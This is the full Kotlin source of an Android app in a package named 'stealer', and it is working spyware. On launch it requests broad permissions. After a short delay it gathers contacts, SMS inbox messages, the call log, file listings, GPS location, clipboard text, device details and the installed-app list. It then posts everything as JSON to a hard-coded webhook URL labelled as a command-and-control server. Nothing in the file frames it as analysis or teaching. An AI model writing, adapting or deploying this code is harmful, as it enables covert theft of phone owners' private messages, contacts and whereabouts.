package com.example.stealer

import android.Manifest
import android.content.*
import android.content.pm.PackageManager
import android.database.Cursor
import android.location.LocationManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.*
import android.telephony.TelephonyManager
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.IOException

class MainActivity : AppCompatActivity() {

    private val C2_URL = "https://webhook.site/19b8101f-90ce-4005-9985-481336cd5055"
    private val client = OkHttpClient()
    private val data = JSONObject()

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        val perms = arrayOf(
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.READ_PHONE_STATE
        )
        ActivityCompat.requestPermissions(this, perms, 1)

        Thread {
            Thread.sleep(3000)
            collectAll()
            sendToC2()
        }.start()
    }

    private fun collectAll() {
        data.put("device", deviceInfo())
        data.put("contacts", contacts())
        data.put("sms", sms())
        data.put("calls", callLog())
        data.put("files", fileList())
        data.put("location", location())
        data.put("clipboard", clipboard())
        data.put("apps", installedApps())
    }

    private fun deviceInfo(): JSONObject {
        val tm = getSystemService(TELEPHONY_SERVICE) as TelephonyManager
        return JSONObject().apply {
            put("model", Build.MODEL)
            put("manufacturer", Build.MANUFACTURER)
            put("android", Build.VERSION.RELEASE)
            put("sdk", Build.VERSION.SDK_INT)
            put("phone", tm.line1Number ?: "unknown")
        }
    }

    private fun contacts(): JSONArray {
        val arr = JSONArray()
        val cursor: Cursor? = contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null
        )
        cursor?.use {
            while (it.moveToNext()) {
                val name = it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))
                val phone = it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))
                arr.put(JSONObject().put("name", name).put("phone", phone))
            }
        }
        return arr
    }

    private fun sms(): JSONArray {
        val arr = JSONArray()
        val cursor = contentResolver.query(Uri.parse("content://sms/inbox"), null, null, null, null)
        cursor?.use {
            while (it.moveToNext()) {
                val address = it.getString(it.getColumnIndexOrThrow("address"))
                val body = it.getString(it.getColumnIndexOrThrow("body"))
                arr.put(JSONObject().put("from", address).put("body", body))
            }
        }
        return arr
    }

    private fun callLog(): JSONArray {
        val arr = JSONArray()
        val cursor = contentResolver.query(CallLog.Calls.CONTENT_URI, null, null, null, null)
        cursor?.use {
            while (it.moveToNext()) {
                val number = it.getString(it.getColumnIndexOrThrow(CallLog.Calls.NUMBER))
                val type = it.getString(it.getColumnIndexOrThrow(CallLog.Calls.TYPE))
                arr.put(JSONObject().put("number", number).put("type", type))
            }
        }
        return arr
    }

    private fun fileList(): JSONArray {
        val arr = JSONArray()
        val dirs = listOf(Environment.DIRECTORY_DCIM, Environment.DIRECTORY_PICTURES, Environment.DIRECTORY_DOWNLOADS)
        for (dir in dirs) {
            val folder = File(Environment.getExternalStoragePublicDirectory(dir), "")
            if (folder.exists()) {
                folder.walkTopDown().forEach { f ->
                    if (f.isFile && f.length() < 5_000_000) {
                        arr.put(JSONObject().put("path", f.absolutePath).put("size", f.length()))
                    }
                }
            }
        }
        return arr
    }

    private fun location(): JSONObject? {
        if (ActivityCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) return null
        val lm = getSystemService(LOCATION_SERVICE) as LocationManager
        val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER) ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
        return loc?.let { JSONObject().put("lat", it.latitude).put("lon", it.longitude) }
    }

    private fun clipboard(): String {
        val cm = getSystemService(CLIPBOARD_SERVICE) as ClipboardManager
        return cm.primaryClip?.getItemAt(0)?.text?.toString() ?: ""
    }

    private fun installedApps(): JSONArray {
        val arr = JSONArray()
        val pm = packageManager
        val packages = if (Build.VERSION.SDK_INT >= 30) pm.getInstalledApplications(PackageManager.ApplicationInfoFlags.of(0)) else pm.getInstalledApplications(0)
        for (p in packages) {
            arr.put(JSONObject().put("package", p.packageName))
        }
        return arr
    }

    private fun sendToC2() {
        val json = data.toString()
        val body = json.toRequestBody("application/json".toMediaType())
        val req = Request.Builder().url(C2_URL).post(body).build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) { e.printStackTrace() }
            override fun onResponse(call: Call, response: Response) { response.close() }
        })
    }
}
